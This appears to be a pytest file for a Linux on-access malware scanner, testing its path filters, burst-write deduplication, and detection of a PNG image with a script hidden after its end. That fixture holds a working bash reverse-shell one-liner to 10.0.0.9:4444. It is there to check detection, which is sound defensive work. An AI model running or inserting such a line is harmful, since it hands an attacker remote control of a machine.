"""Root-free logic of the on-access fanotify watcher: which files it scans and
how it de-duplicates burst writes. The fanotify syscall layer itself needs root
and is exercised manually; here we pin the filtering and dedup decisions."""

import struct
import zlib
from pathlib import Path

from aegisx_api.operator.scan import scan_bytes
from aegisx_api.operator.scan_watch import _DEFAULT_MAX_BYTES, _Dedup, _default_roots, _should_scan


def _png_with_trailing(payload: bytes) -> bytes:
    def chunk(t: bytes, d: bytes) -> bytes:
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d) & 0xFFFFFFFF)

    png = (
        b"\x89PNG\r\n\x1a\n"
        + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0))
        + chunk(b"IDAT", zlib.compress(b"\x00\xff\xff\xff"))
        + chunk(b"IEND", b"")
    )
    return png + payload


def test_block_decision_flags_image_with_embedded_script() -> None:
    # What --block scans via the fanotify fd: a PNG carrying a hidden reverse shell.
    data = _png_with_trailing(b"\n#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.9/4444 0>&1\n")
    report = scan_bytes(data, "cute-cat.png")
    assert report.hits and report.score >= 60  # -> on-access blocking would DENY


def test_block_decision_allows_a_clean_file() -> None:
    report = scan_bytes(b"just my holiday notes\nnothing to see here\n", "notes.txt")
    assert report.score < 60  # -> on-access blocking would ALLOW


def _write(path: Path, data: bytes = b"x") -> str:
    path.write_bytes(data)
    return str(path)


def test_dedup_scans_once_then_skips_bursts() -> None:
    dedup = _Dedup(capacity=4)
    assert dedup.fresh(1, 100) is True
    assert dedup.fresh(1, 100) is False  # same file written again -> skip
    assert dedup.fresh(1, 101) is True


def test_dedup_evicts_least_recent() -> None:
    dedup = _Dedup(capacity=2)
    dedup.fresh(1, 1)
    dedup.fresh(1, 2)
    dedup.fresh(1, 3)  # evicts (1,1)
    assert dedup.fresh(1, 1) is True  # (1,1) was evicted, counts as fresh again
    assert dedup.fresh(1, 2) is True  # (1,2) was evicted by (1,1) insertion


def test_scans_a_regular_file_under_a_watched_root(tmp_path: Path) -> None:
    roots = [str(tmp_path)]
    target = _write(tmp_path / "download.sh", b"#!/bin/sh\n")
    assert _should_scan(target, roots, _DEFAULT_MAX_BYTES) is True


def test_skips_paths_outside_the_watched_roots(tmp_path: Path) -> None:
    other = tmp_path / "other"
    other.mkdir()
    target = _write(other / "f", b"data")
    assert _should_scan(target, [str(tmp_path / "watched")], _DEFAULT_MAX_BYTES) is False


def test_skips_churny_directories_and_partial_downloads(tmp_path: Path) -> None:
    roots = [str(tmp_path)]
    cache = tmp_path / ".cache"
    cache.mkdir()
    assert _should_scan(_write(cache / "f"), roots, _DEFAULT_MAX_BYTES) is False
    git = tmp_path / ".git"
    git.mkdir()
    assert _should_scan(_write(git / "f"), roots, _DEFAULT_MAX_BYTES) is False
    assert _should_scan(_write(tmp_path / "movie.part"), roots, _DEFAULT_MAX_BYTES) is False
    assert _should_scan(_write(tmp_path / "x.tmp"), roots, _DEFAULT_MAX_BYTES) is False


def test_skips_directories_empty_and_oversize(tmp_path: Path) -> None:
    roots = [str(tmp_path)]
    sub = tmp_path / "sub"
    sub.mkdir()
    assert _should_scan(str(sub), roots, _DEFAULT_MAX_BYTES) is False
    assert _should_scan(_write(tmp_path / "empty", b""), roots, _DEFAULT_MAX_BYTES) is False
    big = _write(tmp_path / "big.bin", b"x")
    assert _should_scan(big, roots, max_bytes=0) is False


def test_default_roots_include_home() -> None:
    roots = _default_roots()
    assert any(r == Path.home().as_posix() or r == str(Path.home()) for r in roots)
